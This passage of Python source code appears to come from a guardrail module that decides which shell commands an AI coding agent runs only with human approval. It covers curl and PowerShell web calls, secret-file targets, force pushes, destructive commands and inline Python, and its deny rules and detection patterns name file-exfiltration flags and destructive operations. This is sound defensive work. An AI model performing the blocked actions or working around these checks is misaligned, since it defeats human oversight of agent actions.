            return "unrecognized"  # A bare word that is neither method nor item.
        # A ``name=value`` body-field item.
        _fname, _eseq, value = t.partition("=")
        v = str(value).lstrip()
        while v[:1] in ("=", ":"):
            v = v[1:].lstrip()
        if v.startswith("@"):
            return "deny"  # A file reference in any separator spelling.
    return "ok"


def _cp_scan_powershell(toks: list) -> str:
    """Strict allow-list scan of one Windows PS invocation (iwr/irm/
    invoke-webrequest/invoke-restmethod).

    Allow-listed parameters pass in space and ``-Param:value`` attached forms
    with their inline values; file in/out, session and redirect parameters and
    ``@``-referencing bodies hard-deny; unknown parameters disqualify.
    """
    idx = 1
    n = len(toks)
    while idx < n:
        tok = str(toks[idx])
        low = tok.lower()
        if not low.startswith("-"):
            if tok.startswith(("http://", "https://")):
                idx += 1  # A positional URI; the caller counts URLs.
                continue
            return "unrecognized"
        name, sep, attached = low.partition(":")
        if not name.startswith("-"):
            return "unrecognized"
        if sep:
            # The attached ``-Param:value`` form.
            if name in _PS_DANGER_PARAMS or name.startswith("-out"):
                return "deny"
            if name == "-body":
                if not _cp_inline_value_is_safe(attached):
                    return "deny"
                idx += 1
                continue
            if name == "-timeoutsec":
                if not _CP_NUMERIC_RE.match(attached.strip()):
                    return "unrecognized"
                idx += 1
                continue
            if name in _PS_ALLOW_PARAMS:
                idx += 1
                continue
            return "unrecognized"
        # The space-separated ``-Param value`` form.
        if name in _PS_DANGER_PARAMS or name.startswith("-out"):
            return "deny"
        if name in _PS_ALLOW_PARAMS:
            nxt = _cp_next_token(toks, idx)
            if nxt is None:
                return "unrecognized"
            if name == "-body":
                if not _cp_inline_value_is_safe(nxt):
                    return "deny"
                idx += 2
                continue
            if name == "-timeoutsec":
                if not _CP_NUMERIC_RE.match(str(nxt).strip()):
                    return "unrecognized"
                idx += 2
                continue
            idx += 2
            continue
        return "unrecognized"
    return "ok"


def _cp_strict_flag_scan(stem: str, toks: list, *, proj=None, cwd=None) -> str:
    """Dispatch the per-executable strict flag allow-list scan.

    Returns "ok" / "deny" / "unrecognized" (see ``_cp_scan_curl``). The stem is
    expected to be in ``_CP_HTTP_EXES``; anything else scans "unrecognized" and
    disqualifies (fail closed). ``proj`` / ``cwd`` reach the curl scanner's
    ``@file`` fence check (wp-4y0.57); the other scanners ignore them.
    """
    if stem == "curl":
        return _cp_scan_curl(toks, proj=proj, cwd=cwd)
    if stem == "wget":
        return _cp_scan_wget(toks)
    if stem in ("http", "httpie"):
        return _cp_scan_httpie(toks)
    if stem in ("iwr", "irm", "invoke-webrequest", "invoke-restmethod"):
        return _cp_scan_powershell(toks)
    return "unrecognized"


def _classify_wolfeden_control_plane_segment(
    segment: str,
    exe_stem: str,
    eff_tokens: list[str],
    *,
    caller_role=None,
    has_bound_project: bool = False,
    self_init: bool = False,
    proj=None,
    cwd=None,
) -> tuple[str, str]:
    """Strict single-segment allow-list verdict for a WolfeDen control-plane call.

    Returns (verdict, reason):

    * ("allow", "") -- an allow-listed Alpha/Den Lead control-plane call: a safe
      loopback GET, an allow-listed comms/preview POST, or a project-bound board/
      runs/reply write. The caller may treat it as Tier 1.
    * ("deny", reason) -- a control-plane call that stays Tier 3 for every role:
      DELETE, admin/config route, malformed/off-loopback/traversal URL, multiple
      URLs, unrecognized method, an unsafe flag or file reference (P0-1), or an
      unsafe set-preview.py / channel-post.py invocation (wp-m2a.5).
    * (None, "") -- not a control-plane segment for this role: the caller keeps
      its existing behavior (a non-allow-listed write still gets the blanket
      Tier-3 ":4100" reason; an unrecognized GET stays Tier 2).
    """
    if not _is_alpha_control_plane_role(caller_role):
        return (None, "")
    # wp-4y0.24: the self_init bootstrap exception applies ONLY to an Alpha whose
    # session is mid-bootstrap (WOLFEDEN_SELF_INIT=1 from the authoritative run
    # meta). Den Lead and every other role never get it; the server-side H9 check
    # re-validates the same state from the run meta regardless.
    eff_self_init = bool(self_init) and str(caller_role or "").strip().lower() == "alpha"
    seg = str(segment or "").strip()
    if not seg:
        return (None, "")
    stem = str(exe_stem or "").strip().lower()
    toks = [str(t) for t in (eff_tokens or [])]

    # python SCRIPTS/<helper>.py loopback helpers (set-preview.py, channel-post.py).
    if stem in _PYTHON_EXES:
        if 2 <= len(toks):
            base = toks[1].replace("\\", "/").rsplit("/", 1)[-1]
            if base == "set-preview.py":
                if not _CP_HELPER_ENV_OVERRIDE_RE.search(seg) and _is_safe_set_preview_call(toks):
                    return ("allow", "")
                return ("deny", _CP_DENY_PREVIEW)
            if base == "channel-post.py":
                # wp-m2a.5: strict path, loopback, env-override, and zero-wake flag
                # allow-list; any unsafe flag or env override is a hard Tier-3 deny.
                if _is_safe_channel_post_call(toks, raw_segment=seg):
                    return ("allow", "")
                return ("deny", _CP_DENY_CHANNEL_POST)
        # Any other python invocation (python -c, other scripts) is not allow-listed;
        # it keeps its existing verdict (write calls still hit the blanket Tier-3 rule).
        return (None, "")

    if stem not in _CP_HTTP_EXES:
        return (None, "")

    # P0-1 (wp-4y0.23 review): strict per-executable flag allow-list. A denied
    # vector is Tier 3 for every role; an unrecognized flag disqualifies the
    # segment so it can never reach Tier 1. wp-4y0.57: proj / cwd reach the curl
    # scanner's fence-checked ``@file`` data allowance.
    flag_status = _cp_strict_flag_scan(stem, toks, proj=proj, cwd=cwd)
    if flag_status == "deny":
        return ("deny", _CP_DENY_UNSAFE_FLAG)
    if flag_status != "ok":
        return (None, "")

    urls = [t for t in toks if t.startswith(("http://", "https://"))]
    if len(urls) != 1:
        return ("deny", _CP_DENY_MULTI_URL if 1 < len(urls) else _CP_DENY_MALFORMED)
    # No extra non-http scheme smuggled in beside the single allowed URL.
    for t in toks:
        if t != urls[0] and _CP_ANY_SCHEME_RE.match(t):
            return ("deny", _CP_DENY_MALFORMED)
    # Method first: the query-string allowance (P2-6) depends on it, and a denied
    # flag never reaches URL parsing.
    method = _extract_cp_method(stem, toks)
    if method is None:
        return ("deny", _CP_DENY_MALFORMED)
    if method not in _CP_KNOWN_METHODS:
        return ("deny", _CP_DENY_METHOD)
    segs = _parse_cp_loopback_url(urls[0], allow_query=method in ("GET", "HEAD"))
    if segs is None:
        return ("deny", _CP_DENY_MALFORMED)
    if method == "DELETE":
        return ("deny", _CP_DENY_DELETE)
    if _cp_route_is_admin(segs, method, self_init=eff_self_init):
        return ("deny", _CP_DENY_ADMIN)
    if method in ("GET", "HEAD"):
        if _cp_get_allowed(segs):
            return ("allow", "")
        return (None, "")
    if method == "POST":
        if _cp_post_allowed(segs, has_bound_project, self_init=eff_self_init, caller_role=caller_role):
            return ("allow", "")
        return (None, "")
    if method == "PATCH":
        if _cp_patch_allowed(segs, has_bound_project):
            return ("allow", "")
        return (None, "")
    # PUT / OPTIONS: never allow-listed; the blanket Tier-3 reason covers them.
    return (None, "")


def _alpha_control_plane_command_verdict(
    command: str,
    *,
    caller_role,
    has_bound_project: bool,
    self_init: bool = False,
    proj=None,
    cwd=None,
) -> tuple[str, str]:
    """Whole-command verdict for one (unchained) shell command targeting :4100.

    Parses the command the same way the Tier-3 segment walk does (benign redirects
    stripped, wrappers peeled) and defers to the segment classifier. Commands that
    cannot be parsed into a single safe segment are not allow-listed (None, "").
    """
    if not _is_alpha_control_plane_role(caller_role):
        return (None, "")
    cleaned = _BENIGN_REDIRECT_RE.sub(" ", str(command or ""))
    if not cleaned.strip():
        return (None, "")
    # Residual shell metacharacters shlex cannot model safely: not allow-listed.
    if _UNSAFE_SHELL_META_RE.search(cleaned):
        return (None, "")
    try:
        raw_tokens = [t.strip("\"'") for t in shlex.split(cleaned, posix=(os.name != "nt")) if t.strip("\"'")]
    except ValueError:
        raw_tokens = [t.strip("\"'") for t in cleaned.split() if t.strip("\"'")]
    if not raw_tokens:
        return (None, "")
    exe_stem, eff_tokens = _unwrap_wrapper_tokens(raw_tokens)
    if not exe_stem or not eff_tokens:
        return (None, "")
    return _classify_wolfeden_control_plane_segment(
        cleaned.strip(), exe_stem, eff_tokens,
        caller_role=caller_role, has_bound_project=has_bound_project,
        self_init=self_init, proj=proj, cwd=cwd,
    )


def _eval_segment_shell_reasons(
    segment: str,
    *,
    project=None,
    cwd=None,
    caller_role=None,
    self_init=False,
    projects_dir=None,
) -> list[str]:
    """Evaluate one shell segment (from any chain level) for Tier-3 escalation reasons."""
    reasons: list[str] = []
    cleaned_seg = _BENIGN_REDIRECT_RE.sub(" ", str(segment or "")).strip()
    if not cleaned_seg:
        return reasons
    if is_protected_secret_target(cleaned_seg):
        reasons.append("protected secret target requires human approval")
    try:
        raw_tokens = [t.strip("\"'") for t in shlex.split(cleaned_seg, posix=(os.name != "nt")) if t.strip("\"'")]
    except ValueError:
        raw_tokens = [t.strip("\"'") for t in cleaned_seg.split() if t.strip("\"'")]
    if not raw_tokens:
        return reasons
    exe_stem, eff_tokens = _unwrap_wrapper_tokens(raw_tokens)
    if not exe_stem or not eff_tokens:
        return reasons

    # Destructive / raw-shell / find / inline-python guardrails.
    if exe_stem in _DESTRUCTIVE_CHAIN_EXES:
        reasons.append(f"destructive command '{exe_stem}' requires human approval")
    elif exe_stem in _RAW_SHELL_EXES:
        reasons.append(f"raw shell '{exe_stem}' requires human approval")
    elif exe_stem == "find" and any(str(t).strip().lower() in _FIND_DANGEROUS_FLAGS for t in eff_tokens[1:]):
        reasons.append("find with -delete/-exec requires human approval")
    elif exe_stem in _PYTHON_EXES and any(t == "-c" for t in eff_tokens[1:]):
        if re.search(r"\b(?:os\.system|subprocess|shutil\.rmtree|open\s*\()", cleaned_seg, re.IGNORECASE):
            reasons.append("python -c with filesystem or subprocess execution requires human approval")

    # wp-h9q.7: untracked headless agent CLIs and audit-trail-stripping flags
    # (Standing Rule #8) — always Tier 3 in both Gate 0 modes.
    if exe_stem in _UNTRACKED_AGENT_CLI_EXES:
        reasons.append(
            f"untracked headless agent CLI '{exe_stem}' requires human approval (Standing Rule #8)"
        )
    if "--no-session-persistence" in str(cleaned_seg).lower():
        reasons.append(
            "--no-session-persistence violates tracked child audit trail (Standing Rule #8)"
        )

    # rg / grep / git grep ignore-rule bypasses.
    if _is_rg_grep_ignore_bypass(exe_stem, eff_tokens):
        reasons.append("search that ignores ignore rules (rg/grep bypass) requires human approval")

    # ops/admin/cloud CLIs.
    if exe_stem in _OPS_CLOUD_TIER3_EXES:
        reasons.append(f"ops/cloud CLI '{exe_stem}' requires human approval")
    if exe_stem in ("admin", "admin.py"):
        reasons.append("ops/admin CLI 'admin.py' requires human approval")
    elif exe_stem in _PYTHON_EXES:
        # wp-4y0.51 security review (glm-pro a1679d, must-fix 1): fail-closed
        # module-exec scan.
        # * ``-m <module>``: ``admin`` and every ``admin.*`` form hits; trailing
        #   positional script arguments are skipped ONLY for the explicit safe
        #   non-executing allow-list (_PYTHON_SAFE_ARG_MODULES) — every other
        #   module (runpy, pdb, trace, doctest, code, timeit, cProfile, foo, ...)
        #   executes what it is handed, so its trailing args stay under the
        #   ``admin.py`` / ``admin`` scan, and remaining tokens keep being
        #   scanned for a sneaky ``-m admin`` / ``-c ...admin...``.
        # * ``-c <code>``: the code string is the whole program (admin regex);
        #   later tokens are ``sys.argv`` for it, so positional script checks
        #   turn off, but -m/-c tokens keep being scanned.
        # * Short-option clusters (``-um``, ``-madmin``, ``-c'import admin'``,
        #   ``-Xfaulthandler``) parse with getopt semantics: ``m``/``c``/``X``/
        #   ``W`` take the rest of the cluster, or the next token when the
        #   cluster ends and that token does not start with ``-``.
        admin_hit = False
        idx_py = 1
        script_seen = False
        mod_seen = False      # a -m module was seen
        safe_arg_mod = False  # ...and it is in the safe non-executing allow-list
        code_mode = False     # -c seen: later tokens are sys.argv, not scripts
        while idx_py < len(eff_tokens):
            tok = str(eff_tokens[idx_py])
            if tok == "-m" and idx_py + 1 < len(eff_tokens):
                mod_name = str(eff_tokens[idx_py + 1]).strip().lower()
                if _python_module_is_admin(mod_name):
                    admin_hit = True
                    break
                mod_seen = True
                safe_arg_mod = mod_name in _PYTHON_SAFE_ARG_MODULES
                idx_py += 2
                continue
            if tok == "-c" and idx_py + 1 < len(eff_tokens):
                code_str = str(eff_tokens[idx_py + 1])
                if re.search(r"\badmin(?:\.py)?\b", code_str, re.IGNORECASE):
                    admin_hit = True
                    break
                # The code string is the program; later tokens are sys.argv for
                # it: positional script checks turn off, -m/-c tokens keep being
                # scanned (a sneaky second module/code still hits).
                code_mode = True
                idx_py += 2
                continue
            if (
                tok in ("-X", "-W")
                and idx_py + 1 < len(eff_tokens)
                and not str(eff_tokens[idx_py + 1]).startswith("-")
            ):
                # ``-X <opt>`` / ``-W <arg>`` consume the next token as a flag
                # value, so it is never a script positional (keep scanning:
                # ``python -X faulthandler -m admin`` / ``... admin.py`` stay blocked).
                idx_py += 2
                continue
            if tok.startswith("-") and not tok.startswith("--") and len(tok) > 1:
                # Short-option cluster: find the first value-taking option
                # (m/c/X/W). Its value is the rest of the cluster, or the next
                # token when the cluster ends and that token does not start
                # with ``-`` (``-um admin``, ``-madmin``, ``-c'import admin'``).
                value_ch = None
                cluster_val = None
                cluster_next = False
                idx_c = 1
                while idx_c < len(tok):
                    ch = tok[idx_c]
                    if ch in ("m", "c", "X", "W"):
                        value_ch = ch
                        inline = tok[idx_c + 1:]
                        if inline:
                            cluster_val = inline
                        elif (
                            idx_py + 1 < len(eff_tokens)
                            and not str(eff_tokens[idx_py + 1]).startswith("-")
                        ):
                            cluster_next = True
                        break
                    idx_c += 1
                if value_ch in ("m", "c"):
                    if cluster_next:
                        payload = str(eff_tokens[idx_py + 1])
                    elif cluster_val is not None:
                        payload = cluster_val
                    else:
                        payload = None
                    if payload is not None:
                        if value_ch == "m":
                            # Strip surrounding quotes: a POSIX shell joins
                            # ``-m'admin'`` into ``-madmin`` (module admin).
                            mod_low = payload.strip().strip("\"'").strip().lower()
                            if _python_module_is_admin(mod_low):
                                admin_hit = True
                                break
                            mod_seen = True
                            safe_arg_mod = mod_low in _PYTHON_SAFE_ARG_MODULES
                        else:
                            code_mode = True
                            # The non-POSIX Windows tokenizer can split a
                            # clustered quoted -c value across tokens
                            # (``-c'import` + ``admin'``): while the inline
                            # payload carries an unclosed quote, keep joining
                            # following tokens so the code check sees the whole
                            # string.
                            while (
                                payload[:1] in ("'", '"')
                                and (payload.count("'") % 2 or payload.count('"') % 2)
                                and idx_py + 1 < len(eff_tokens)
                            ):
                                idx_py += 1
                                payload += " " + str(eff_tokens[idx_py]).strip("\"'")
                            if re.search(r"\badmin(?:\.py)?\b", payload, re.IGNORECASE):
                                admin_hit = True
                                break
                # Advance past the cluster (and past its value token when the
                # value came from the next token).
                idx_py += 2 if cluster_next else 1
                continue
            if tok.startswith("-"):
                idx_py += 1
                continue
            base = pathlib.PurePath(tok.replace("\\", "/")).name.lower()
            if code_mode or safe_arg_mod:
                # -c: later tokens are sys.argv for the inline code. Safe
                # non-executing module: trailing arguments are tool arguments
                # (brg_6831143688: ``python -m ruff check admin.py``).
                idx_py += 1
                continue
            if mod_seen:
                # A non-allow-listed module (runpy/pdb/trace/doctest/...) may
                # execute what it is handed: every trailing positional stays a
                # scan target (``python -m runpy admin.py``).
                if base in ("admin.py", "admin"):
                    admin_hit = True
                    break
            elif not script_seen:
                # No module: only the first positional is the script Python
                # executes; later positionals are arguments to it (``python
                # run_tests.py admin.py`` passes admin.py as data, it is not run).
                script_seen = True
                if base == "admin.py":
                    admin_hit = True
                    break
            idx_py += 1
        if admin_hit:
            reasons.append("ops/admin CLI 'admin.py' requires human approval")

    # doctl: every invocation is Tier 3 except read-only ``doctl apps get|list-deployments|logs``
    # under the app-ops preset.
    if exe_stem == "doctl":
        doctl_read_ok = (
            _project_has_preset(project, "app-ops")
            and len(eff_tokens) >= 3
            and eff_tokens[1].lower() == "apps"
            and eff_tokens[2].lower() in ("get", "list-deployments", "logs")
        )
        if not doctl_read_ok:
            reasons.append("ops/cloud CLI 'doctl' requires human approval")

    # gh: default-deny Tier 3 for every invocation except the explicit read-only allow-list
    # (plus read-only ``gh api``, the opt-in ``app-ops`` safe ``gh pr merge`` exemption, and
    # the wp-4y0.51 safe ``gh pr create`` exemption for Alpha/Den Lead under
    # ``gate0_mode = autonomous_in_fence``).
    if exe_stem == "gh" and len(eff_tokens) >= 3 and eff_tokens[1].lower() == "pr" and eff_tokens[2].lower() == "merge":
        lows = [str(t).strip().lower() for t in eff_tokens]
        if any(
            low in ("--admin", "--auto", "--delete-branch", "-d")
            or low.startswith("--admin=")
            or low.startswith("--auto=")
            or low.startswith("--delete-branch=")
            for low in lows
        ):
            reasons.append("gh pr merge --admin/--auto/--delete-branch requires human approval")
        elif _project_has_preset(project, "app-ops") and _is_safe_gh_pr_merge_segment(eff_tokens):
            pass  # allow-listed safe merge under app-ops
        elif not _is_safe_gh_pr_merge_segment(eff_tokens):
            reasons.append("gh pr merge without --match-head-commit requires human approval")
        else:
            reasons.append("gh pr merge requires human approval (cloud or production mutation)")
    elif (
        exe_stem == "gh"
        and len(eff_tokens) >= 3
        and eff_tokens[1].lower() == "pr"
        and eff_tokens[2].lower() == "create"
        and _gh_pr_create_exemption_applies(
            eff_tokens, project=project, cwd=cwd, caller_role=caller_role, projects_dir=projects_dir
        )
    ):
        pass  # wp-4y0.51: allow-listed safe ``gh pr create`` for Alpha/Den Lead in autonomous mode
    elif exe_stem == "gh":
        lows = [str(t).strip().lower() for t in eff_tokens]
        top = lows[1] if len(lows) >= 2 else ""
        sub_gh = lows[2] if len(lows) >= 3 else ""
        gh_readonly_ok = (
            (top in _GH_READONLY_TOPLEVEL)
            or ((top, sub_gh) in _GH_READONLY_SUBCOMMANDS)
            or (top == "api" and not _is_gh_api_write_segment(eff_tokens))
        )
        if not gh_readonly_ok:
            reasons.append("destructive or mutating gh command requires human approval")

    # git guardrails: push to main/force/hard-reset/clean, stash, and -C writes outside the fence.
    if exe_stem == "git":
        sub, sub_args, gdirs = _parse_git_subcommand(eff_tokens)
        if sub == "push":
            if _is_git_push_to_protected_branch(eff_tokens):
                reasons.append("git push to main/master requires human approval")
            if any(
                str(a).strip().lower() in ("-f", "--force", "--force-with-lease")
                or str(a).strip().lower().startswith("--force-with-lease=")
                for a in sub_args
            ):
                reasons.append("git push --force requires human approval")
        elif sub == "reset" and any(str(a).strip().lower() == "--hard" for a in sub_args):
            reasons.append("git reset --hard requires human approval")
        elif sub == "clean" and any(
            str(a).strip().lower() == "--force" or re.match(r"^-[A-Za-z]*f", str(a).strip())
            for a in sub_args
        ):
            reasons.append("git clean -f requires human approval")
        elif sub == "stash" and not (len(sub_args) == 1 and str(sub_args[0]).strip().lower() == "list"):
            reasons.append("git stash mutates state shared across worktrees and requires human approval")
        if project is not None and gdirs and sub in _GIT_WRITE_SUBCOMMANDS:
            for gdir in gdirs:
                if not evaluate_project_path_fence(project, gdir, is_write=True, cwd=cwd)["allowed"]:
                    reasons.append(
                        f"git write outside active worktree/project fence ('{gdir}') requires human approval"
                    )
                    break

    # Non-GET HTTP calls targeting localhost WolfeDen (:4100). An Alpha/Den Lead
    # segment is exempt only when the strict control-plane allow-list returns
    # "allow" for it; every other role and every non-allow-listed call keeps the
    # exact blanket Tier-3 reason unchanged.
    _cp_is_alpha = _is_alpha_control_plane_role(caller_role)
    _cp_is_4100 = _cp_is_alpha and bool(_WOLFEDEN_4100_RE.search(segment))
    if _cp_is_4100:
        _has_bound = bool(
            project is not None
            and str(project.get("id") or "").strip()
            and str(project.get("root_cwd") or project.get("cwd") or "").strip()
        )
        _cp_verdict, _cp_reason = _classify_wolfeden_control_plane_segment(
            segment, exe_stem, eff_tokens,
            caller_role=caller_role, has_bound_project=_has_bound,
            self_init=self_init, proj=project, cwd=cwd,
        )
    if _is_wolfeden_non_get_http_segment(segment, exe_stem, eff_tokens):
        if not (_cp_is_4100 and _cp_verdict == "allow"):
            reasons.append("non-GET HTTP call to localhost WolfeDen (:4100) requires human approval")
    if _cp_is_4100 and _cp_verdict == "deny" and _cp_reason and _cp_reason not in reasons:
        # Fail-closed specific denial for control-plane calls: DELETE, admin routes,
        # traversal, malformed/off-loopback URL, multiple URLs, unrecognized method,
        # an unsafe flag or file reference (P0-1), or an unsafe set-preview.py /
        # channel-post.py call (wp-m2a.5).
        reasons.append(_cp_reason)

    # Shell file mutations outside the project write fence.
    if project is not None:
        for target in _shell_file_mutation_targets(segment):
            if not evaluate_project_path_fence(project, target, is_write=True, cwd=cwd)["allowed"]:
                reasons.append(f"shell write outside the project fence ('{target}') requires human approval")
                break
    return reasons


#: Git push flags that consume the following token as their value.
_GIT_PUSH_VALUE_FLAGS = ("--repo", "-o", "--push-option", "--receive-pack", "--exec", "--signed")


def _git_push_positional_args(sub_args: list[str]) -> list[str]:
    """Return the positional (non-flag) args of a ``git push`` invocation."""
    args = [str(a) for a in (sub_args or [])]
    out = []
    idx = 0
    while idx < len(args):
        tok = args[idx]
        low = tok.lower()
        if tok.startswith("-"):
            if low in _GIT_PUSH_VALUE_FLAGS and idx + 1 < len(args):
                idx += 2
                continue
            idx += 1
            continue
        out.append(tok)
        idx += 1
    return out


def _normalize_ref_destination(ref: str) -> str:
    """Normalize a push refspec's destination to a bare branch name (lowercased)."""
    text = str(ref or "").strip()
    if text.startswith("+"):
        text = text[1:]
    if ":" in text:
        text = text.split(":", 1)[1]
    text = text.strip()
    for prefix in ("refs/heads/", "refs/remotes/", "origin/"):
        if text.lower().startswith(prefix):
            text = text[len(prefix):]
    return text.strip().lower()


def _is_git_push_to_protected_branch(tokens: list[str]) -> bool:
    """Return True when a ``git push`` targets main/master (including a delete refspec)."""
    sub, sub_args, _gdirs = _parse_git_subcommand(tokens)
    if sub != "push":
        return False
    positional = _git_push_positional_args(sub_args)
    if not positional:
        return False
    protected = ("main", "master")
    # positional[0] may be a remote name (origin) or a bare branch/refspec.
    first = _normalize_ref_destination(positional[0])
    if first in protected:
        return True
    for ref in positional[1:]:
        if _normalize_ref_destination(ref) in protected:
            return True
    return False


def _is_tier3_rule_string(rule: str) -> str:
    """Return a human reason when ``rule`` is Tier 3 / destructive / unsafe, else ''."""
    cleaned = str(rule or "").strip()
    if not cleaned:
        return ""
    if is_protected_secret_target(cleaned):
        return "rules targeting protected secret files are Tier 3"
    if _is_blanket_or_root_rule(cleaned):
        return "blanket wildcard or root rules are Tier 3"

    m_file = _FILE_TOOL_CALL_RE.match(cleaned)
    if m_file:
        inner = m_file.group(1).strip().replace("\\", "/")
        if ".." in inner.split("/"):
            return "rules escaping their directory are Tier 3"
        return ""

    m_skill = _SKILL_TOOL_CALL_RE.match(cleaned)
    if m_skill:
        inner = m_skill.group(1).strip()
        if not inner or ".." in inner or not _SAFE_SKILL_NAME_RE.match(inner):
            return "unsafe Skill rules are Tier 3"
        return ""

    if cleaned.lower().startswith("mcp__"):
        return ""

    m_shell = re.match(r"^(Bash|PowerShell|run_command)\s*\((.*)\)$", cleaned, re.IGNORECASE)
    if m_shell:
        inner = m_shell.group(2).strip()
        prefix = inner[:-2].strip() if inner.endswith(":*") else inner
        reason = _tier3_shell_reasons(prefix)
        if reason:
            return reason
        # Reject overly broad single-token interpreter/wrapper/multi-tool rules (e.g. Bash(python:*), Bash(git:*), Bash(find:*)).
        try:
            toks = [t.strip("\"'") for t in shlex.split(prefix, posix=True) if t.strip("\"'")]
        except ValueError:
            return "unparseable shell rule prefix"
        if not toks:
            return "empty shell rule prefix"
        exe_base = pathlib.PurePath(toks[0].replace("\\", "/")).name
        exe_stem = _EXE_SUFFIX_RE.sub("", exe_base.lower())
        if exe_stem in _CHAIN_WRAPPER_EXES:
            return f"wrapper executable '{exe_stem}' cannot be delegated as a project rule"
        if len(toks) == 1 and exe_stem in _BROAD_INTERPRETER_OR_WRAPPER_EXES:
            return f"broad rule for '{exe_stem}' requires a specific safe subcommand"
        if exe_stem in ("python", "python3", "py") and any(t == "-c" for t in toks[1:]):
            return "inline python -c rules cannot be delegated"
        if exe_stem in ("node", "nodejs", "perl", "ruby") and any(t in ("-e", "--eval") for t in toks[1:]):
            return f"inline {exe_stem} eval rules cannot be delegated"
        if exe_stem == "deno" and len(toks) >= 2 and toks[1].lower() == "eval":
            return "deno eval rules cannot be delegated"
        if exe_stem == "find" and any(t.lower() in _FIND_DANGEROUS_FLAGS for t in toks[1:]):
            return "find with -delete/-exec cannot be delegated"
        return ""

    if cleaned.lower().startswith(("webfetch", "skill", "read", "edit", "write", "glob", "grep")):
        return ""
    return _tier3_shell_reasons(cleaned)


def _all_tier3_shell_segments(command: str) -> list[str]:
    """Chain segments of ``command`` plus every segment inside recursive command substitutions."""
    cmd = str(command or "")
    segments = list(_split_tier3_shell_segments(cmd))
    inners, _malformed = _extract_all_substitution_segments(cmd)
    for inner in inners:
        for seg in _split_tier3_shell_segments(inner):
            if seg not in segments:
                segments.append(seg)
    return segments


def _tier3_shell_reasons(command: str) -> str:
    """Return a human reason when a shell command string is destructive/unsafe, else ''."""
    cmd = str(command or "").strip()
    if not cmd:
        return ""
    low = cmd.lower()
    if re.search(r"\bgit\s+push\b[^\n]*?(?:--force|--force-with-lease|(?:^|\s)-f(?:\s|$))", low):
        return "git push --force is Tier 3"
    if re.search(r"\bgit\s+reset\s+--hard\b", low):
        return "git reset --hard is Tier 3"
    if re.search(r"\bgit\s+clean\b[^\n]*?(?:-\w*f|--force)", low):
        return "git clean -f is Tier 3"
    for pattern in _CLOUD_MUTATION_PATTERNS:
        if pattern.search(cmd):
            return "cloud/production mutation commands are Tier 3"
    for segment in _split_shell_chain(cmd) or [cmd]:
        parsed = _parse_shell_segment(segment)
        if parsed is None:
            continue
        _exe_base, exe_stem, _tokens = parsed
        if exe_stem in _RAW_SHELL_EXES:
            return "raw shells and eval/iex are Tier 3"
        if exe_stem in _DESTRUCTIVE_CHAIN_EXES:
            return "destructive commands are Tier 3"
        if exe_stem == "git" and _is_git_push_to_protected_branch(_tokens):
            return "git push to main/master is Tier 3"
    if _is_shell_command_unparseable_or_obfuscated(cmd):
        return "unparseable or obfuscated shell command is Tier 3"
    for segment in _all_tier3_shell_segments(cmd):
        seg_reasons = _eval_segment_shell_reasons(segment)
        if seg_reasons:
            return seg_reasons[0]
    return ""


def _project_permission_rule_record(rule_rec: dict) -> dict:
    return {
        "id": str(rule_rec.get("id") or ""),
        "rule": str(rule_rec.get("rule") or ""),
        "tool_name": str(rule_rec.get("tool_name") or ""),
        "added_by_thread_id": str(rule_rec.get("added_by_thread_id") or ""),
        "added_by_tier": str(rule_rec.get("added_by_tier") or ""),
        "added_by_handle": str(rule_rec.get("added_by_handle") or ""),
        "reason": str(rule_rec.get("reason") or ""),
        "created_at": str(rule_rec.get("created_at") or ""),
    }


def add_project_permission_rule(
    project_id,
    rule,
    *,
    actor_thread_id=None,
    actor_tier="human",
    actor_handle="",
    reason="",
    projects_dir=None,
) -> dict:
    """Add one validated, non-Tier-3 rule to a project's store, with an audit entry."""
    path = project_permissions_path(project_id, projects_dir=projects_dir)
    pid = str(project_id or "").strip()
    clean_rule = validate_rule(rule)
    tier3_reason = _is_tier3_rule_string(clean_rule)
    if tier3_reason:
        raise ValueError(f"Tier 3 rules cannot be delegated to a project: {tier3_reason}")

    now_iso = _now_iso()
    with _PERMISSIONS_LOCK:
        data = _load_project_permissions_unlocked(path, pid)
        existing = next(
            (r for r in data["rules"] if str(r.get("rule") or "") == clean_rule),
            None,
        )
        if existing is not None:
            rule_rec = _project_permission_rule_record(existing)
            duplicate = True
        else:
            rule_rec = {
                "id": "prule_" + uuid.uuid4().hex[:8],
                "rule": clean_rule,
                "tool_name": _extract_tool_name_from_rule(clean_rule),
                "added_by_thread_id": str(actor_thread_id or "").strip(),
                "added_by_tier": str(actor_tier or "human").strip().lower(),
                "added_by_handle": str(actor_handle or "").strip().lower(),
                "reason": str(reason or "").strip()[:300],
                "created_at": now_iso,
            }
            data["rules"].append(rule_rec)
            duplicate = False
            data["audit"].append(
                _normalize_project_audit_entry(
                    {
                        "ts": now_iso,
                        "tier": rule_rec["added_by_tier"] or "human",
                        "decision": "rule_added",
                        "tool_name": rule_rec["tool_name"],
                        "target_summary": clean_rule,
                        "matched_rule_id": rule_rec["id"],
                        "matched_preset": "",
                        "actor_thread_id": rule_rec["added_by_thread_id"],
                        "actor_tier": rule_rec["added_by_tier"],
                        "actor_handle": rule_rec["added_by_handle"],
                        "rule_id": rule_rec["id"],
                        "rule": clean_rule,
                        "reason": rule_rec["reason"],
                        "detail": rule_rec["reason"],
                    }
                )
            )
            data["audit"] = data["audit"][-MAX_PROJECT_PERMISSION_AUDIT:]
            _atomic_write_json(path, data)

    return {"ok": True, "rule": rule_rec, "duplicate": duplicate, "permissions": data}


def revoke_project_permission_rule(
    project_id,
    rule_id,
    *,
    actor_thread_id=None,
    actor_tier="human",
    actor_handle="",
    projects_dir=None,
) -> dict:
    """Remove one delegated rule by id, with an audit entry. Raises LookupError when absent."""
    path = project_permissions_path(project_id, projects_dir=projects_dir)
    pid = str(project_id or "").strip()
    target_id = str(rule_id or "").strip()
    with _PERMISSIONS_LOCK:
        data = _load_project_permissions_unlocked(path, pid)
        removed = next((r for r in data["rules"] if str(r.get("id") or "") == target_id), None)
        if removed is None:
            raise LookupError("Permission rule not found")
        data["rules"] = [r for r in data["rules"] if str(r.get("id") or "") != target_id]
        data["audit"].append(
            _normalize_project_audit_entry(
                {
                    "ts": _now_iso(),
                    "tier": str(actor_tier or "human").strip().lower(),
                    "decision": "rule_revoked",
                    "tool_name": str(removed.get("tool_name") or ""),
                    "target_summary": str(removed.get("rule") or ""),
                    "matched_rule_id": target_id,
                    "actor_thread_id": str(actor_thread_id or "").strip(),
                    "actor_tier": str(actor_tier or "human").strip().lower(),
                    "actor_handle": str(actor_handle or "").strip().lower(),
                    "rule_id": target_id,
                    "rule": str(removed.get("rule") or ""),
                }
            )
        )
